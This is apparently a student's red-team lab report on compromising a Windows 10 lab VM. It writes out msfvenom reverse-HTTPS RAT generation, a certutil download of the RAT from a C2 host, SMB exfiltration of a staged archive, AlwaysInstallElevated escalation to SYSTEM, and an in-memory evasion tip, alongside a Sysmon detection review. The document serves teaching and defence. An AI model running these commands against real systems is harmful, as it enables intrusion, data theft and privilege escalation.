# Lab Exercise: Post-Exploitation and Local Privilege Escalation Operations

## Objective
#### Students will simulate a `Red Team` operation involving initial access, reconnaissance, data exfiltration, and local privilege escalation. The exercise requires students to document their methodology in a formal penetration testing report and articulate the technical weaknesses exploited during each phase.

#### For screenshots, do not piece together long output. Generally, showing the command and the first few lines of output is sufficient

## Executive Summary:

 **This campaign simulated a full intrusion against a Windows 10 workstation, beginning with access as the standard user champuser and ending with complete SYSTEM control. The most significant finding was a local security policy misconfiguration that allowed any standard user to install packages with elevated rights, which made privilege escalation to SYSTEM straightforward. Along the way, the host proved easy to enumerate with built-in tools, and collected data was staged and compressed before being moved off the system over an alternate channel. Several of these actions were noisy enough to be caught by standard monitoring, while the exfiltration step was far quieter. These results point to a clear need for tighter application control, tighter policy settings that remove the escalation path, and stronger handling of temporary and staged files so sensitive data is not left exposed.**
***

## Phase 0: RAT Development
#### Objective: Create and explain the options used to create a RAT and set up a listener.

1. Create **2** `RATs` using msfvenom’s `reverse_https` meterpeter module and **don’t use a port below 12000**.
2. Set up one listener for the Phase 1 attack below.

### Documentation Requirement for Phase 0
* **Report Section:** Document the exact commands used to generate the payloads and configure the listener. For each parameter set using set, provide a brief justification explaining why that specific value was selected (e.g., matching the LHOST from payload generation, selecting a high port for stealth).

#### In Kali, Generate the `RATs` (Remote Access Trojan)
```
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.25 LPORT=22222 -f exe -o rat1.exe
```

```
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.17.25 LPORT=33333 -f exe -o rat2.exe
```




#### Configure the Listener/Handler:
```
msfconsole -q
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.25
set LPORT 22222
exploit
```

#### Justification for the specific value in the configuration
`use exploit/multi/handler`- This command generates the generic listener module, which waits for a **Meterpreter** callback from the target (Windows VM) and turns it into a session.

`set payload windows/x64/meterpreter/reverse_https`- Tells the handler exactly what to expect, and it must match the payload built with **msfvenom**.

`set LHOST 10.0.17.25`- This sets the address that the handler listens on to my **Kali/C2** machine, matching the LHOST baked into the payload.

`set LPORT 22222`- This sets the port that the handler listens on, matching the payload’s LPORT so the callback connects.

`exploit`- Makes the handler listen, launching the module and waiting for the session.

* Output Screenshots:
<img width="939" height="505" alt="image" src="https://github.com/user-attachments/assets/f441163e-5b86-4510-9b5a-5f3ffd6af9fd" />

<img width="809" height="272" alt="image" src="https://github.com/user-attachments/assets/acf23791-2283-421c-8ea1-3b3f13a3d3b4" />




***

## Phase 1: Initial Access and Payload Deployment
#### Objective: Establish a foothold on the Windows 10 target as the user `champuser`. Students must choose one of two distinct access vectors to deploy a Remote Access Trojan (RAT).


### Option B: Darknet Credential Simulation
**In this scenario, students simulate obtaining valid credentials from a compromised darknet database.**

1. Authentication: Authenticate to the Windows 10 host using the stolen champuser credentials using RDP graphical login for authentication.

#### In a second Kali terminal, I go to the folder holding my RAT and serve it:
```
python3 -m http.server 8000
```


#### Enable Remote Desktop on your Windows 10 VM through System Properties 
*  Settings → System → Remote Desktop → toggle **On**
Output Screenshots:
<img width="984" height="775" alt="image" src="https://github.com/user-attachments/assets/4ff6150a-4820-4d04-b336-cb928cc50c06" />


#### In Kali use `xfreerdp3` RDP client to connect to the Windows 10 VM
* Command:
```
xfreerdp3 /v:10.0.17.50 /u:champuser '/p:Ch@mpl@1n!25' /cert:ignore
```

* Proof:
<img width="1502" height="937" alt="image" src="https://github.com/user-attachments/assets/764142f4-3826-4e22-98a1-3dd5222ea8f9" />






2. Payload Deployment: Once authenticated, open a command prompt and download the RAT binary from the C2 server using standard CLI download utilities.
* Output Screenshot:
<img width="1504" height="842" alt="image" src="https://github.com/user-attachments/assets/8084f7b7-7db3-4c09-a474-1bef4c5b9c74" />

3. Execution: Execute the downloaded RAT via the command line to establish a Meterpreter session.
* Command to execute:
```
C:\Users\champuser\Desktop\rat1.exe
```

4. Verification: Confirm successful deployment by showing on Kali the opened session.
* Output Screenshot:
<img width="1478" height="365" alt="image" src="https://github.com/user-attachments/assets/c3c54f4f-0694-4253-8749-2bedc420ce30" />


***

## General Constraints for Phase 1
* Privilege Level: The resulting session must be champuser (Standard User). Attempts to escalate privileges immediately in this phase is not relevant and defeats the purpose of the Local Privilege Escalation in Phase 4.
* Interface Usage: No GUI applications may be launched to manage the host, navigate directories, or verify service status. All verification must be achieved through command-line output.

## Documentation for Phase 1
**Report Section:**
1. Describe the chosen access vector and the social engineering or credential acquisition premise.

* Vector: Stolen credential access (Option B), Darknet Credential Simulation.
* Premise: Valid credentials for the standard user champuser were obtained from a compromised darknet database dump. Using those credentials, I the attacker, authenticated directly to the Windows 10 host `(10.0.17.50)` over RDP. A RAT was downloaded from the C2 server `(10.0.17.25)` over the command line and executed to establish a Meterpreter session. This models the common real-world pattern where leaked credentials, rather than an exploit, are the initial foothold.

2. Provide a breakdown of the initial sessions output on the C2 server. Define what each column/field represents (e.g., ID, Type, Information, User, Host).
#### To get this info I must type: `background` in my meterpreter session:
* Looks like:
```
meterpreter > background
```
#### `background` takes me back to the msf prompt where I can then type `sessions`
* Looks like:
<img width="1385" height="316" alt="image" src="https://github.com/user-attachments/assets/32ae4efa-07d7-4aec-9ca3-81046ead28c9" />

***
* Breakdown:

`Id`- The number Metasploit assigns to the session.

`Type`- The kind of session and its architecture, for example `meterpreter x64/windows` tells us it is a full Meterpreter agent running as 64-bit on Windows.

`Information`- The privilege the user has, in this case it displays the user's name and the computer name.

`Connection`- The network path of the session. It displays the C2 server's address and port pointing to the target's address and port.  The left side is the listener and the right side is the target with its ephemeral source port.


***

3. List the specific CLI commands used to verify the foothold was established as champuser.
* `sysinfo`
* `getuid`
* Output Screenshot:
<img width="948" height="281" alt="image" src="https://github.com/user-attachments/assets/3df51316-7ed4-43e3-87e4-b0a15ea82acb" />









## Phase 2: Host Enumeration and Data Staging
#### Objective: Perform comprehensive reconnaissance on the Windows 10 host using a mix of Meterpreter modules and custom scripting.

1. Module Execution: Utilize at least five (5) distinct Meterpreter modules to gather system information from the Phase 1 attack.
* sysinfo
* getuid
* getprivs
* ipconfig
* ps



2. Custom Script Deployment: Download the enumeration file from the "Staging and Exfiltration" module you created to the Windows 10 host. Execute the script to perform additional enumeration.

#### For a fresh download I'm going to make a new directory called C:\week6 and create an `enumerate_w6.bat` with all 17 commands from the previous assignment.
* Output Screenshot:
<img width="970" height="578" alt="image" src="https://github.com/user-attachments/assets/fea6d076-dfd4-4fbb-8370-260d37399519" />

<img width="718" height="532" alt="image" src="https://github.com/user-attachments/assets/855d339f-26e0-425e-9a37-76c9a68e8ca2" />

* File Execution:
<img width="993" height="670" alt="image" src="https://github.com/user-attachments/assets/f741f31d-848d-49a2-8062-6676751e64f7" />
<img width="855" height="438" alt="image" src="https://github.com/user-attachments/assets/bafc3042-9a3a-4900-94e2-dd3abdfeb455" />


3. Data Consolidation: Compress and stage the compressed file for exfiltration.
* Commands:
```
cd "C:\Program Files\7-Zip"
```

```
7z.exe a -pSec335 C:\week6\enum_w6.7z C:\week6\*.txt
```

```
dir C:\week6\enum_w6.7z
```


* Output Screenshot:
<img width="955" height="691" alt="image" src="https://github.com/user-attachments/assets/df6a0860-7031-4c90-b859-01baf668f133" />

```
dir C:\week6
```

* Output Screenshot:
<img width="1229" height="808" alt="image" src="https://github.com/user-attachments/assets/cb95ba09-21bc-4177-b07a-66a25ad52c00" />



***

### Documentation for Phase 2
**Report Section:**
1. Create a table listing each Meterpreter module used, the specific command executed, and a summary of the critical information retrieved (e.g., sysinfo -> OS version, architecture).

| # | Command | Information the Command Gathers |
|---|---|---|
| 1 | sysinfo | OS version, build 17763, x64 architecture, hostname |
| 2 | getuid | Current user context, confirms champuser |
| 3 | getprivs | Privileges the champuser token holds |
| 4 | ipconfig | Network interfaces, the (target) `10.0.17.50` address, subnet, gateway |
| 5 | ps | Running processes with PIDs and the account they run as |

* Post a screenshot of each command output:
* Output Screenshots:
<img width="905" height="887" alt="image" src="https://github.com/user-attachments/assets/a09e2748-822e-4b48-bbc6-b2ad77fdc687" />

<img width="1473" height="900" alt="image" src="https://github.com/user-attachments/assets/7bde47eb-80f8-45d3-af01-4a2e1d1b1155" />

2. Explain the purpose of the custom enumeration script and how its output was integrated into the final data package.
* The custom enumeration script, `enumerate_w6.bat`, is a batch script built from **LOLBins**. Rather than depending only on Meterpreter’s built-in modules, it uses native Windows commands to enumerate the host and redirects each command’s output to its own numbered text file in a dedicated working directory **(C:\week6)**. The script’s output is a set of individual text files, then they were consolidated into a single archive so the entire enumeration result could be moved.
3. Document the compression tool chosen and the command used to stage the file for exfiltration.
* Take screenshots of the staged file, the output showing the files were compressed:
<img width="955" height="691" alt="image" src="https://github.com/user-attachments/assets/df6a0860-7031-4c90-b859-01baf668f133" />

<img width="1229" height="808" alt="image" src="https://github.com/user-attachments/assets/cb95ba09-21bc-4177-b07a-66a25ad52c00" />

***


### Phase 3: Non-Standard Data Exfiltration
#### Objective: Exfil the consolidated log file using a protocol other than HTTP/HTTPS to evade standard network monitoring. Note, other than HTTPS doesn’t mean you can’t use OpenSSL/TLS.

1. Exfiltration: Transfer the archive to the **C2 server** using a **non-standard** exfiltration method. Acceptable methods include `DNS` tunneling, `ICMP` encapsulation, `SMB` file sharing, raw sockets with `netcat/ncat`, etc. Standard web protocols are not allowed for this specific step.
2. Verification on c2: On the C2 server, decompress the archive and verify the integrity and readability of at least one file.

### Documentation for Phase 3
**Report Section:**

1. Identify the exfiltration method used.
* I'm going to do **SMB** SMB file transfer over TCP 445 from the target (Windows) to the C2 (Kali).
2. Provide a technical justification for this choice, specifically addressing how it evades standard network monitoring compared to HTTP/HTTPS.
* `SMB` is the standard Windows file-sharing protocol and is embedded on internal networks, so SMB traffic on port 445 blends in with routine file operations. Unlike `HTTP/HTTPS`, it does not pass through web proxies, `TLS inspection`, or URL/content logging, which is where most enterprise monitoring is concentrated. A file moved over `SMB` looks like ordinary internal activity rather than an outbound data transfer to a perimeter or host sensor focused on web traffic.
3. Detail how an organization could detect this specific exfiltration method (e.g., beaconing patterns, unusual port usage).
* SMB is expected between workstations and file servers or domain controllers, so SMB sessions to an unexpected or non-infrastructure host are a strong signal. Other detection points include: outbound connections on 445 to an IP that is not a known file server, a large or unusual volume of data leaving over SMB, and new share mappings **(net use)** to unfamiliar hosts.
4. Include the commands used to decompress the archive on the C2 server and verify file integrity (e.g., ls, cat of a sample file).
#### SMB file transfer
* Make the folder first:
```
mkdir -p /home/kali/loot
```
* Set up an SMB server pointed at the `/home/kali/` folder to catch the file:
```
sudo impacket-smbserver loot /home/kali/loot -smb2support -user champU -password champP
```

* Output Screenshot:
<img width="1038" height="645" alt="image" src="https://github.com/user-attachments/assets/d429289f-1ba7-4340-a66e-51995fd7afc8" />


* On the Windows host via RDP, map the share and copy the archive over:
```
net use \\10.0.17.25\loot /user:champU champP
```

```
copy C:\week6\enum_w6.7z \\10.0.17.25\loot\
```

* Output Screenshot:
<img width="1054" height="584" alt="image" src="https://github.com/user-attachments/assets/851b54c9-c5fd-4275-a2a8-4ce77eefbeb2" />


#### **Verification on C2**
* Back on Kali, decompress and verify:
* 4 commands:
```
cd /home/kali/loot
```
```
7z x enum_w6.7z -pSec335
```
```
ls -l
```
```
head -20 01_user_groups_privs.txt
```

* Screenshot the files listed after extraction and show the output of one file:
<img width="1070" height="610" alt="image" src="https://github.com/user-attachments/assets/83245922-8882-4b98-a674-4937227fae5c" />

<img width="1412" height="941" alt="image" src="https://github.com/user-attachments/assets/b76351a8-9bd9-4b67-ae63-f24b4e3db4f9" />

***

### Phase 4: Local Privilege Escalation (LPE)
#### Objective: Identify a local vulnerability, exploit it to gain SYSTEM privileges, and verify access from the attacker's machine.

1. Vulnerability Scanning: Perform a scan of the local Windows environment to identify available LPE vulnerabilities. Tools may include searchsploit, [Metasploit auxiliary scanners](https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/post/multi/recon/local_exploit_suggester.md), or custom scripts.
* Scan Screenshots:
<img width="1514" height="899" alt="image" src="https://github.com/user-attachments/assets/f6b4042f-7f2e-48d8-8079-16bc7c8b0d7a" />

<img width="1137" height="217" alt="image" src="https://github.com/user-attachments/assets/6a37eb2e-7a40-454f-8499-12aecda80282" />

<img width="1510" height="937" alt="image" src="https://github.com/user-attachments/assets/8b68a3ef-d774-48dc-933e-073385c033b2" />

<img width="1513" height="905" alt="image" src="https://github.com/user-attachments/assets/7a77472a-ce0d-415b-b4b0-b820b2b2e05b" />

<img width="1512" height="904" alt="image" src="https://github.com/user-attachments/assets/07d2a9f0-4c38-4e52-bed3-b1ccbd254e0d" />


#### When I first did the scan it paused at 1 out of 69 and eventually failed.
#### The session was dead even though `sessions -l` showed it being active.
#### The truth was revealed when I did `getuid` and `sysinfo`, and both failed .
#### So I had to restart the session. Since Real-Time Protections had reset my `rat1.exe` was wiped so in order to restart the session I had to generate the `RAT` again, start the handler again, do `certutil` via `cmd`, and execute the `RAT`.



2. Exploitation: Select one identified vulnerability and execute an exploit payload to elevate privileges from champuser to nt authority\system.
* Always_install_elevated:
* Output Screenshot:
<img width="1513" height="904" alt="image" src="https://github.com/user-attachments/assets/2778e512-aa8c-4cd3-9e29-536eea0bdac2" />

3. Verification on Target: Confirm SYSTEM access on the Windows 10 host by showing the user in the Metasploit session, which must be running in the SYSTEM context.
* Command:
```
getuid
```
* Output Screenshot:
<img width="1127" height="372" alt="image" src="https://github.com/user-attachments/assets/5af9fd22-188b-40c4-8359-1af61ed4b0e7" />

4. Verification on c2: Demonstrate that the Kali Linux system now has access to resources restricted to SYSTEM users by running vssadmin and creating a volume shadow copy. Then use vssadmin to show the shadow copy was created.

* Commands:
```
shell
```
```
C:\Windows\Sysnative\wbem\wmic.exe shadowcopy call create Volume='C:\'
```
```
C:\Windows\Sysnative\vssadmin.exe list shadows
```
* Output Screenshot:
<img width="1119" height="902" alt="image" src="https://github.com/user-attachments/assets/4b9bd359-7593-4224-957c-178bdf9d05a4" />

### Documentation for Phase 4 (Critical)
**Report Section:**

#### Provide a detailed technical analysis of the chosen vulnerability:
1. Specific name and CVE identifier:
* `AlwaysInstallElevated` - **MITRE T1548.002**
2. Root cause of the weakness (e.g., insecure buffer handling, misconfigured service permissions):
* Both the HKLM and HKCU AlwaysInstallElevated registry policy keys are set to 1. This policy instructs the Windows Installer service to install any MSI package with SYSTEM privileges, regardless of the invoking user’s rights. This is a configuration weakness, not a code flaw.
3. Mechanism by which the exploit bypasses standard security controls:
* This exploit packages a payload into an MSI and invokes Windows Installer, which, because of the policy, will run the installer (and the payload) in the SYSTEM context. This bypasses the normal standard-user privilege boundary without needing any kernel or memory corruption bug.
4. Link the enumeration findings from Phase 2 to the selection of this specific LPE vector.
* I chose this vector because it is a registry and policy misconfiguration, which is the same kind of data gathered/revealed during enumeration. Also `AlwaysInstallElevated` was reliable and had zero risk of crash.
5. Include the output of `vssadmin` list shadows as proof of SYSTEM access on the C2 server:
<img width="1119" height="902" alt="image" src="https://github.com/user-attachments/assets/4b9bd359-7593-4224-957c-178bdf9d05a4" />

***


### Phase 5: Log Analysis and Detection Evasion Review
#### Objective: Analyze Windows Sysmon logs to identify all executions related to this exercise and assess detection coverage.

1. Log Collection: Retrieve the Microsoft-Windows-Sysmon-Operational logs from the Windows 10 target
* Commands:
```
wevtutil epl Microsoft-Windows-Sysmon/Operational C:\temp\sysmon.evtx
```
```
dir C:\temp\sysmon.evtx
```

* Output Screenshot:
<img width="1064" height="450" alt="image" src="https://github.com/user-attachments/assets/c26eec47-c629-4964-98ce-f02d11cc9777" />

2. Execution Hunting: Hunt through the logs to find all Windows process creations (Event ID 1) related to the activities performed in Phases 1 through 4. This includes:
* The initial payload execution.
* Any child processes spawned by the RAT or enumeration scripts.
* Commands executed for exfiltration and privilege escalation.

#### Open Event Viewer via RDP:
* Action menu -> Open Saved Log, browse to **C:\temp\sysmon.evtx**, open it.
* With that log selected, right-click it -> **Filter Current Log**, and in the Event IDs box type 1, then OK.
* Looks like:
<img width="1473" height="886" alt="image" src="https://github.com/user-attachments/assets/836ac45d-8ccd-4aec-8930-dd37ac0c1c71" />

* To find my activity, I used **Find** (or Ctrl+F) and search for each name one at a time: `rat1`, `certutil`, `enumerate`, `7z`, `net`, `msiexec`, `wmic`, `vssadmin`. Each hit shows the full event with Image, CommandLine, and ParentImage in the General tab, which is exactly what fills your table

* Screenshots of my Activity:
<img width="979" height="888" alt="image" src="https://github.com/user-attachments/assets/050aa158-8955-4fde-968b-d8742e6ae437" />


3. Detection Review: For each identified execution, determine if it would be flagged by standard enterprise detection rules (e.g., Sigma rules). Note any executions that might have gone undetected and explain why.
### Documentation for Phase 5
**Report Section:**

1. Create a table listing each significant execution found in the Sysmon logs: Timestamp, Process Name, Parent Process, and Command Line Arguments.

| # | Ctrl+F Keyword | Timestamp | Process Name | Parent Process | CMD Line Arguments |
|---|---|---|---|---|---|
| 1 | rat1 | 6:21:52 AM | msiexec.exe | rat1.exe | msiexec.exe /quiet /package C:\Users\CHAMPU~1\AppData\Local\Temp\phnYIKIdYmi.msi |
| 2 | certutil | 6:14:25 AM | CertUtil.exe | cmd.exe | certutil -urlcache -f http://10.0.17.25:8000/rat1.exe C:\Users\champuser\Desktop\ratl.exe |
| 3 | 7z | 9:53:09 PM | 7z.exe | cmd.exe | 7z.exe a -pSec335 C:\week6\enum_w6.7z C:\week6\*.txt |
| 4 | enumerate_w6 | 9:40:33 PM | CertUtil.exe | cmd.exe | certutil -urlcache -f http://10.0.17.25:8000/enumerate_w6.bat C:\week6\enumerate_w6.bat |
| 5 | wmic | 6:30:52 AM | wmic.exe | cmd.exe | C:\Windows\Sysnative|wbem\wmic.exe shadowcopy call create Volume='C:\' |
| 6 | vssadmin | 6:31:40 AM | VSSADMIN.EXE | cmd.exe | C:\Windows\Sysnative\vssadmin.exe list shadows |

2. Provide an analysis of which executions were likely detected by standard security monitoring and which were not.
* Several of the executions would likely be caught by standard monitoring. Using `certutil` to download the `RAT` in Phase 1 is a well-known technique that almost every detection ruleset flags. In Phase 4, `rat1.exe` launching `msiexec` to run an MSI from the Temp folder matches `AlwaysInstallElevated` signatures, and the `wmic shadow copy` creation and `vssadmin` usage are heavily watched because they are tied to **ransomware**.
3. Suggest one improvement to the detection logic or one change to your TTPs that would have reduced the likelihood of detection for a specific phase.
* One change to my Tactics, Techniques, and Procedures would be avoiding the use of certutil to download the RAT over HTTP.  It is one of the most heavily signatured techniques and was most detectable in the whole operation. Instead, I could have delivered the payload in-memory through the existing C2 channel. This leaves nothing for a certutil-download rule to catch and no suspicious binary written to disk.

